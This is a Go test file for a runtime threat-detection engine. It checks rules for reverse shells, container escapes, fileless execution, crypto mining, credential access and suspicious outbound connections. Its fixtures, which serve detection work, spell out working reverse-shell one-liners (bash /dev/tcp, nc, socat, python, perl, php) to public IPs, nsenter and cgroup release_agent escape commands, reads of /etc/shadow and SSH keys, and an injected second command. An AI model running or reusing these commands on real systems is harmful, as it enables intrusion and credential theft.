package ebpf

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func TestRuleMetadata(t *testing.T) {
	want := map[string]struct {
		severity models.Severity
		mitre    string
		title    string
	}{
		RuleReverseShell:       {models.SeverityCritical, "T1059.004", "Interactive reverse shell detected"},
		RuleContainerEscape:    {models.SeverityCritical, "T1611", "Container escape attempt detected"},
		RuleMemfdExec:          {models.SeverityCritical, "T1620", "Fileless or shared-memory binary execution"},
		RuleCryptoMiner:        {models.SeverityHigh, "T1496", "Cryptocurrency mining activity detected"},
		RuleCredentialAccess:   {models.SeverityHigh, "T1003.008", "Unauthorized credential store access"},
		RuleUnexpectedPrivEsc:  {models.SeverityHigh, "T1548", "Unexpected privilege escalation to root"},
		RuleSuspiciousOutbound: {models.SeverityHigh, "T1071", "Unexpected outbound public connection from service daemon"},
		RuleAgenticReconBurst:  {models.SeverityHigh, "T1082", "Agentic reconnaissance burst detected"},
		RuleAgenticExploitLoop: {models.SeverityHigh, "T1059", "Agentic exploitation loop detected"},
		RuleOffensiveTooling:   {models.SeverityCritical, "T1588.002", "Offensive security tooling execution detected"},
		RuleAgenticAttackChain: {models.SeverityCritical, "T1059", "Correlated agentic attack chain detected"},
		RuleCanaryAccess:       {models.SeverityCritical, "T1083", "Canary trap file access detected"},
	}
	for id, exp := range want {
		got, ok := RuleMetadata(id)
		if !ok {
			t.Fatalf("RuleMetadata(%q) not found", id)
		}
		if got.RuleID != id {
			t.Errorf("%s: RuleID = %q", id, got.RuleID)
		}
		if got.Severity != exp.severity {
			t.Errorf("%s: Severity = %q, want %q", id, got.Severity, exp.severity)
		}
		if got.MITRETechnique != exp.mitre {
			t.Errorf("%s: MITRE = %q, want %q", id, got.MITRETechnique, exp.mitre)
		}
		if got.Title != exp.title {
			t.Errorf("%s: Title = %q, want %q", id, got.Title, exp.title)
		}
		if got.Description == "" || got.Remediation == "" {
			t.Errorf("%s: description and remediation must be populated", id)
		}
	}
	if _, ok := RuleMetadata("does-not-exist"); ok {
		t.Fatal("unknown rule reported as found")
	}
}

func TestIsPublicIP(t *testing.T) {
	tests := []struct {
		ip   string
		want bool
	}{
		{"8.8.8.8", true},
		{"185.220.101.47", true},
		{"1.1.1.1", true},
		{"2606:4700:4700::1111", true},
		{"::ffff:8.8.8.8", true},
		{"64:ff9b::8.8.8.8", true},
		{"64:ff9b::a00:1", false},
		{"64:ff9b::a9fe:a9fe", false},
		{"127.0.0.1", false},
		{"10.0.1.5", false},
		{"172.16.0.1", false},
		{"192.168.1.1", false},
		{"100.64.1.2", false},
		{"100.127.255.254", false},
		{"169.254.1.1", false},
		{"224.0.0.1", false},
		{"255.255.255.255", false},
		{"0.0.0.0", false},
		{"::1", false},
		{"::", false},
		{"fe80::1", false},
		{"ff02::1", false},
		{"fc00::1", false},
		{"fd12:3456::1", false},
		{"::ffff:10.0.0.1", false},
		{"", false},
		{"not-an-ip", false},
	}
	for _, tt := range tests {
		if got := IsPublicIP(tt.ip); got != tt.want {
			t.Errorf("IsPublicIP(%q) = %v, want %v", tt.ip, got, tt.want)
		}
	}
}

func TestEvaluateReverseShell(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "bash", Args: "bash -i >& /dev/tcp/185.220.101.47/4444 0>&1"},
		{Comm: "bash", Args: "-i"},
		{Comm: "sh", Args: "-i"},
		{Comm: "bash", Args: "/bin/sh -i"},
		{Comm: "sh", Args: "-c 'bash -i'"},
		{Comm: "nc", Args: "-e /bin/sh 185.220.101.47 4444"},
		{Comm: "ncat", Args: "--sh-exec /bin/sh 185.220.101.47 4444"},
		{Comm: "netcat", Args: "--exec /bin/sh"},
		{Comm: "socat", Args: "tcp:185.220.101.47:4444 exec:/bin/sh"},
		{Comm: "python3", Args: "-c 'import socket,subprocess,os; s=socket.socket(); s.connect((\"1.2.3.4\",4444)); os.dup2(s.fileno(),0)'"},
		{Comm: "python", Args: "-c 'import socket,pty; pty.spawn(\"/bin/sh\")'"},
		{Comm: "python3", Args: "-c 'import socket,subprocess; subprocess.call([\"/bin/sh\"])' connect"},
		{Comm: "perl", Args: "-e 'use Socket; socket(S,PF_INET,SOCK_STREAM,0); exec(\"/bin/sh\")'"},
		{Comm: "php", Args: "-r '$s=fsockopen(\"1.2.3.4\",4444); exec(\"/bin/sh <&3 >&3 2>&3\");'"},
		{Comm: "bash", Args: "mkfifo /tmp/f; nc 1.2.3.4 4444 < /tmp/f"},
		{Comm: "sh", Args: "mkfifo /tmp/f; telnet 1.2.3.4 4444"},
		{Comm: "bash", Args: "exec 3<>/dev/udp/1.2.3.4/53"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleReverseShell {
			t.Errorf("expected reverse shell for comm=%q args=%q, got match=%v ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "bash", Args: "script.sh --verbose"},
		{Comm: "nc", Args: "-zv 8.8.8.8 443"},
		{Comm: "python3", Args: "-c 'print(\"socket\")'"},
		{Comm: "curl", Args: "https://example.com"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected reverse shell match for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestReverseShellRequiresRealInteractiveShell(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "sh", Args: "-i"},
		{Comm: "bash", Args: "-i"},
		{Comm: "bash", Args: "/bin/sh -i"},
		{Comm: "sh", Args: "-c 'bash -i'"},
		{Comm: "zsh", Args: "-ic"},
		{Comm: "dash", Args: "-li"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleReverseShell {
			t.Errorf("expected reverse shell for comm=%q args=%q, got %q ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "git", Args: "push -i"},
		{Comm: "fish", Args: "-i"},
		{Comm: "finish", Args: "-i"},
		{Comm: "flash", Args: "-i"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected reverse shell for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestMemfdExecIgnoresNonExecEvents(t *testing.T) {
	evt := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "curl", Exe: "/dev/shm/x", DestIP: "8.8.8.8"}
	if got, ok := EvaluateEvent(&evt); ok {
		t.Fatalf("unexpected %s match for net_connect with shared-memory exe", got.RuleID)
	}
}

func TestCredentialAccessRequiresTrustedExePath(t *testing.T) {
	untrusted := models.RuntimeEvent{Comm: "sshd", Exe: "/tmp/sshd", FilePath: "/etc/shadow"}
	if got, ok := EvaluateEvent(&untrusted); !ok || got.RuleID != RuleCredentialAccess {
		t.Errorf("expected credential access for untrusted sshd, got %q ok=%v", got.RuleID, ok)
	}
	for _, exe := range []string{"/usr/sbin/sshd", "/usr/sbin/sshd (deleted)"} {
		evt := models.RuntimeEvent{Comm: "sshd", Exe: exe, FilePath: "/etc/shadow"}
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected credential match for exe=%q: %s", exe, got.RuleID)
		}
	}
}

func TestCredentialAccessTrustsSystemdPAMHelpers(t *testing.T) {
	for _, exe := range []string{"", "/usr/lib/systemd/systemd", "/lib/systemd/systemd", "/usr/bin/systemd"} {
		evt := models.RuntimeEvent{Comm: "(systemd)", Exe: exe, FilePath: "/etc/shadow"}
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected credential match for exe=%q: %s", exe, got.RuleID)
		}
	}
	for _, comm := range []string{"systemd-userwork", "systemd-homed"} {
		evt := models.RuntimeEvent{Comm: comm, FilePath: "/etc/shadow"}
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected credential match for comm=%q: %s", comm, got.RuleID)
		}
	}
	spoofed := models.RuntimeEvent{Comm: "(systemd)", Exe: "/tmp/systemd", FilePath: "/etc/shadow"}
	if got, ok := EvaluateEvent(&spoofed); !ok || got.RuleID != RuleCredentialAccess {
		t.Errorf("spoofed (systemd) exe not flagged, got %q ok=%v", got.RuleID, ok)
	}
	unauthorized := models.RuntimeEvent{Comm: "cat", Args: "/etc/shadow"}
	if got, ok := EvaluateEvent(&unauthorized); !ok || got.RuleID != RuleCredentialAccess {
		t.Errorf("unauthorized cat /etc/shadow not flagged, got %q ok=%v", got.RuleID, ok)
	}
}

func TestMatchesAllowlist(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.", "custom-monitor"}
	cases := []struct {
		name string
		evt  models.RuntimeEvent
		want bool
	}{
		{"exe prefix", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "hstgr.agent", Exe: "/dev/shm/hstgr.agent"}, true},
		{"comm exact", models.RuntimeEvent{Comm: "custom-monitor"}, true},
		{"file path", models.RuntimeEvent{Comm: "cat", FilePath: "/dev/shm/hstgr.conf"}, true},
		{"dest ip", models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "agent", DestIP: "10.0.0.5", DestPort: 8125}, false},
		{"unrelated", models.RuntimeEvent{Comm: "vim", Exe: "/usr/bin/vim"}, false},
	}
	for _, tt := range cases {
		if got := MatchesAllowlist(&tt.evt, allowlist); got != tt.want {
			t.Errorf("%s: MatchesAllowlist = %v, want %v", tt.name, got, tt.want)
		}
	}
	if MatchesAllowlist(nil, allowlist) {
		t.Error("nil event matched allowlist")
	}
	destAllow := []string{"10.0.0.5:8125"}
	if !MatchesAllowlist(&models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, DestIP: "10.0.0.5", DestPort: 8125}, destAllow) {
		t.Error("dest ip:port not matched")
	}
	if MatchesAllowlist(&models.RuntimeEvent{Comm: "anything"}, nil) {
		t.Error("empty allowlist matched")
	}
	blank := []string{"", "   "}
	if MatchesAllowlist(&models.RuntimeEvent{Comm: "cat", FilePath: "/etc/shadow"}, blank) {
		t.Error("blank allowlist entries must not match")
	}
}

func TestCredentialAccessTrustsTruncatedSystemdComm(t *testing.T) {
	evt := models.RuntimeEvent{Comm: "systemd-userwor", FilePath: "/etc/shadow"}
	if got, ok := EvaluateEvent(&evt); ok {
		t.Errorf("truncated systemd-userwork comm flagged: %s", got.RuleID)
	}
}

func TestCredentialAccessRejectsSpoofedSystemdPath(t *testing.T) {
	evt := models.RuntimeEvent{Comm: "(systemd)", Exe: "/tmp/(systemd)", FilePath: "/etc/shadow"}
	if got, ok := EvaluateEvent(&evt); !ok || got.RuleID != RuleCredentialAccess {
		t.Errorf("spoofed systemd path not flagged, got %q ok=%v", got.RuleID, ok)
	}
}

func TestAllowlistAntiBypass(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.", "custom-monitor", "198.51.100.5"}

	comment := models.RuntimeEvent{Comm: "bash", Args: "-c 'cat /etc/shadow # /dev/shm/hstgr.'"}
	if match, ok := EvaluateEventWithAllowlist(&comment, allowlist); !ok || match.RuleID != RuleCredentialAccess {
		t.Errorf("Args comment injection bypassed allowlist, got %q ok=%v", match.RuleID, ok)
	}

	substring := models.RuntimeEvent{Comm: "cat", Args: "/etc/shadow custom-monitor"}
	if match, ok := EvaluateEventWithAllowlist(&substring, allowlist); !ok || match.RuleID != RuleCredentialAccess {
		t.Errorf("Args substring bypassed allowlist, got %q ok=%v", match.RuleID, ok)
	}

	for _, evt := range []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "hstgr.agent", Exe: "/dev/shm/hstgr.agent"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Args: "/dev/shm/hstgr.agent --run"},
		{Comm: "custom-monitor"},
	} {
		if !MatchesAllowlist(&evt, allowlist) {
			t.Errorf("legitimate allowlist entry not matched for %+v", evt)
		}
	}

	exact := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "198.51.100.5", DestPort: 443}
	if match, ok := EvaluateEventWithAllowlist(&exact, allowlist); ok {
		t.Errorf("allowlisted destination matched %q", match.RuleID)
	}
	near := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "198.51.100.55", DestPort: 443}
	if match, ok := EvaluateEventWithAllowlist(&near, allowlist); !ok || match.RuleID != RuleSuspiciousOutbound {
		t.Errorf("prefix-near IP bypassed allowlist, got %q ok=%v", match.RuleID, ok)
	}
}

func TestEvaluateEventWithAllowlist(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.", "custom-monitor"}

	allowed := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "hstgr.agent", Exe: "/dev/shm/hstgr.agent", Severity: models.SeverityCritical}
	if match, ok := EvaluateEventWithAllowlist(&allowed, allowlist); ok {
		t.Errorf("allowlisted exec matched %q", match.RuleID)
	}
	if allowed.Severity != models.SeverityInfo || allowed.RuleID != "" || allowed.RuleTitle != "" || allowed.MITRETechnique != "" {
		t.Errorf("allowlisted event not cleared: %+v", allowed)
	}

	evil := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"}
	if match, ok := EvaluateEventWithAllowlist(&evil, allowlist); !ok || match.RuleID != RuleMemfdExec || match.Severity != models.SeverityCritical {
		t.Errorf("evil exec not detected, got %q ok=%v", match.RuleID, ok)
	}

	shadow := models.RuntimeEvent{Comm: "cat", FilePath: "/etc/shadow"}
	if match, ok := EvaluateEventWithAllowlist(&shadow, allowlist); !ok || match.RuleID != RuleCredentialAccess {
		t.Errorf("cat /etc/shadow not detected, got %q ok=%v", match.RuleID, ok)
	}

	blank := models.RuntimeEvent{Comm: "cat", FilePath: "/etc/shadow"}
	if match, ok := EvaluateEventWithAllowlist(&blank, []string{"", "   "}); !ok || match.RuleID != RuleCredentialAccess {
		t.Errorf("blank allowlist suppressed detection, got %q ok=%v", match.RuleID, ok)
	}

	if _, ok := EvaluateEventWithAllowlist(nil, allowlist); ok {
		t.Error("nil event matched")
	}
}

func TestCredentialAccessAllowsRootMaintenanceShadowReads(t *testing.T) {
	allowed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "frontend", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "frontend", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "unattended-upgrade", Exe: "/usr/bin/python3", Args: "/usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown", FilePath: "/etc/gshadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "frontend", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/lib/needrestart/apt-pinvoke -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "needrestart", Exe: "/usr/sbin/needrestart", Args: "/usr/bin/perl -w /usr/sbin/needrestart", FilePath: "/etc/shadow"},
	}
	for i, evt := range allowed {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("allowed[%d] flagged as %s", i, got.RuleID)
		}
	}
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, UID: 1000, Comm: "frontend", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "perl -e 'print 1' /usr/sbin/needrestart", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/tmp/perl", Args: "/tmp/perl /usr/share/debconf/frontend /usr/sbin/needrestart", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart", FilePath: "/root/.ssh/id_rsa"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u /root/.ssh/id_rsa", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl -- /usr/share/debconf/frontend /usr/sbin/needrestart/../evil", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/security/opasswd"},
	}
	for i, evt := range blocked {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCredentialAccess {
			t.Errorf("blocked[%d] not flagged, got %q ok=%v", i, got.RuleID, ok)
		}
	}
}

func TestScopedPathArgsAllowlist(t *testing.T) {
	allowlist := []string{"RUNTIME-MEMFD-EXEC:/dev/shm/hstgr. --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"}
	monitor := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"}
	if match, ok := EvaluateEventWithAllowlist(&monitor, allowlist); ok {
		t.Fatalf("hostinger monitor not allowed: %s", match.RuleID)
	}
	if MatchesAllowlist(&monitor, allowlist) {
		t.Error("rule-scoped entry must not match unscoped MatchesAllowlist")
	}
	if !MatchesAllowlistForRule(&monitor, RuleMemfdExec, allowlist) {
		t.Error("scoped entry did not match its rule")
	}
	if MatchesAllowlistForRule(&monitor, RuleReverseShell, allowlist) {
		t.Error("scoped entry matched unrelated rule")
	}
	caught := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --other"},
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host foo;id"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20 --evil"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu"},
	}
	for i, evt := range caught {
		match, ok := EvaluateEventWithAllowlist(&evt, allowlist)
		if !ok {
			t.Errorf("caught[%d] suppressed", i)
			continue
		}
		if i != 3 && match.RuleID != RuleMemfdExec {
			t.Errorf("caught[%d] rule = %s, want %s", i, match.RuleID, RuleMemfdExec)
		}
	}
	rev := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20 >& /dev/tcp/1.2.3.4/4444"}
	if match, ok := EvaluateEventWithAllowlist(&rev, allowlist); !ok || match.RuleID != RuleReverseShell {
		t.Fatalf("reverse shell from allowed path not caught: %q ok=%v", match.RuleID, ok)
	}
	evil := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"}
	if match, ok := EvaluateEventWithAllowlist(&evil, nil); !ok || match.RuleID != RuleMemfdExec {
		t.Fatalf("empty allowlist must still catch memfd exec: %q ok=%v", match.RuleID, ok)
	}
	if MatchesAllowlist(&models.RuntimeEvent{Comm: "cat"}, []string{"runtime-memfd-exec:"}) {
		t.Error("empty scoped matcher matched")
	}
}

func TestEvaluateContainerEscape(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "nsenter", Args: "-t 1 -m -u -i -n -p"},
		{Comm: "nsenter", Args: "-t1 -m -u"},
		{Comm: "nsenter", Args: "--target=1 --mount --uts"},
		{Comm: "nsenter", Args: "--target 1 --mount"},
		{Comm: "nsenter", Args: "--mount=/proc/1/ns/mnt"},
		{Comm: "mount", Args: "-o bind /proc/1/root /mnt"},
		{Comm: "sh", Args: "mount -t cgroup -o none,name=x x /tmp/x; echo x > release_agent"},
		{Comm: "cat", FilePath: "/var/run/docker.sock", ContainerID: "abcdef123456"},
		{Comm: "curl", Args: "--unix-socket /run/docker.sock http://localhost/containers", ContainerID: "abcdef123456"},
		{Comm: "ctr", FilePath: "/run/containerd/containerd.sock", ContainerID: "abcdef123456"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleContainerEscape {
			t.Errorf("expected container escape for comm=%q args=%q file=%q container=%q, got %q ok=%v",
				evt.Comm, evt.Args, evt.FilePath, evt.ContainerID, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "nsenter", Args: "-t 1234 -m -u"},
		{Comm: "mount", Args: "/dev/sda1 /mnt"},
		{Comm: "cat", FilePath: "/var/run/docker.sock"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected container escape for comm=%q args=%q file=%q: %s", evt.Comm, evt.Args, evt.FilePath, got.RuleID)
		}
	}
}

func TestEvaluateMemfdExec(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/memfd:evil (deleted)"},
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/proc/self/fd/3 memfd:payload"},
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/payload"},
		{Kind: models.RuntimeKindExec, Comm: "sh", Args: "/dev/shm/payload --run"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleMemfdExec {
			t.Errorf("expected memfd exec for exe=%q args=%q, got %q ok=%v", evt.Exe, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "ls", Exe: "/usr/bin/ls", Args: "ls -la /tmp"},
		{Kind: models.RuntimeKindExec, Comm: "cat", Exe: "/usr/bin/cat", Args: "/tmp/file"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected memfd match for exe=%q args=%q: %s", evt.Exe, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateCryptoMiner(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "xmrig", Args: "-o pool.example:3333"},
		{Comm: "bash", Args: "./ethminer -G"},
		{Comm: "cpuminer"},
		{Comm: "nbminer"},
		{Comm: "kdevtmpfsi"},
		{Comm: "kinsing"},
		{Comm: "miner", Args: "-o stratum+tcp://pool.example:3333"},
		{Comm: "miner", Args: "-o stratum+ssl://pool.example:443"},
		{Comm: "miner", Args: "-o stratum2+tcp://pool.example:3333"},
		{Comm: "xmrig", Args: "--donate-level=1"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCryptoMiner {
			t.Errorf("expected crypto miner for comm=%q args=%q, got %q ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "nginx", Args: "-g daemon off;"},
		{Comm: "postgres", Args: "-D /var/lib/postgresql/data"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected crypto match for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateCredentialAccess(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "cat", Args: "/etc/shadow"},
		{Comm: "cat", FilePath: "/etc/gshadow"},
		{Comm: "cat", FilePath: "/etc/security/opasswd"},
		{Comm: "cat", Args: "/root/.ssh/id_ed25519"},
		{Comm: "scp", Args: "-i /root/.ssh/id_rsa user@host:/tmp"},
		{Comm: "exe", Exe: "/usr/bin/evil", Args: "/root/.ssh/id_ecdsa"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCredentialAccess {
			t.Errorf("expected credential access for comm=%q file=%q args=%q, got %q ok=%v",
				evt.Comm, evt.FilePath, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "cat", Args: "/root/.ssh/id_ed25519.pub"},
		{Comm: "sshd", Args: "/etc/shadow"},
		{Comm: "sshd", Exe: "/usr/sbin/sshd", FilePath: "/etc/shadow"},
		{Comm: "sudo", Args: "/etc/shadow"},
		{Comm: "su", Args: "/etc/shadow"},
		{Comm: "passwd", Args: "/etc/shadow"},
		{Comm: "vulnfrog-agent", Args: "/etc/shadow"},
		{Comm: "vulnfrog-agent", Exe: "/usr/local/bin/vulnfrog-agent", FilePath: "/root/.ssh/id_rsa"},
		{Comm: "cron", Args: "/etc/shadow"},
		{Comm: "systemd", Args: "/etc/shadow"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected credential match for comm=%q exe=%q file=%q args=%q: %s",
				evt.Comm, evt.Exe, evt.FilePath, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateUnexpectedPrivEsc(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "bash"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "evil", Exe: "/tmp/evil"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleUnexpectedPrivEsc {
			t.Errorf("expected privesc for comm=%q, got %q ok=%v", evt.Comm, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "sudo"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "su"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "pkexec"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "systemd"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "vulnfrog-agent"},
		{Kind: models.RuntimeKindPrivEsc, UID: 1000, Comm: "bash"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "bash"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected privesc for kind=%q uid=%d comm=%q: %s", evt.Kind, evt.UID, evt.Comm, got.RuleID)
		}
	}
}

func TestEvaluateSuspiciousOutbound(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "185.220.101.47", DestPort: 443},
		{Kind: models.RuntimeKindNetConnect, Comm: "nginx", DestIP: "8.8.8.8"},
		{Kind: models.RuntimeKindNetConnect, Comm: "redis-server", DestIP: "2606:4700:4700::1111"},
		{Kind: models.RuntimeKindNetConnect, Comm: "mysqld", Exe: "/usr/sbin/mysqld", DestIP: "1.1.1.1"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleSuspiciousOutbound {
			t.Errorf("expected outbound for comm=%q ip=%q, got %q ok=%v", evt.Comm, evt.DestIP, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "10.0.1.5"},
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "100.64.1.2"},
		{Kind: models.RuntimeKindNetConnect, Comm: "curl", DestIP: "185.220.101.47"},
		{Kind: models.RuntimeKindExec, Comm: "postgres", DestIP: "185.220.101.47"},
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: ""},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected outbound for kind=%q comm=%q ip=%q: %s", evt.Kind, evt.Comm, evt.DestIP, got.RuleID)
		}
	}
}

func TestEvaluateSeverityAndMetadata(t *testing.T) {
	evt := models.RuntimeEvent{Comm: "bash", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", Severity: models.SeverityInfo}
	got, ok := EvaluateEvent(&evt)
	if !ok {
		t.Fatal("expected match")
	}
	if evt.Severity != models.SeverityCritical {
		t.Errorf("severity not upgraded: %q", evt.Severity)
	}
	if evt.RuleID != RuleReverseShell || evt.RuleTitle != got.Title || evt.MITRETechnique != got.MITRETechnique {
		t.Errorf("event metadata not populated: %+v", evt)
	}

	evt = models.RuntimeEvent{Comm: "xmrig", Severity: models.SeverityCritical}
	if _, ok := EvaluateEvent(&evt); !ok {
		t.Fatal("expected crypto match")
	}
	if evt.Severity != models.SeverityCritical {
		t.Errorf("severity must not downgrade, got %q", evt.Severity)
	}

	evt = models.RuntimeEvent{Comm: "xmrig"}
	if _, ok := EvaluateEvent(&evt); !ok {
		t.Fatal("expected crypto match")
	}
	if evt.Severity != models.SeverityHigh {
		t.Errorf("severity not applied, got %q", evt.Severity)
	}

	evt = models.RuntimeEvent{}
	if _, ok := EvaluateEvent(&evt); ok {
		t.Fatal("unexpected match")
	}
	if evt.Severity != models.SeverityInfo {
		t.Errorf("unmatched empty severity = %q, want info", evt.Severity)
	}

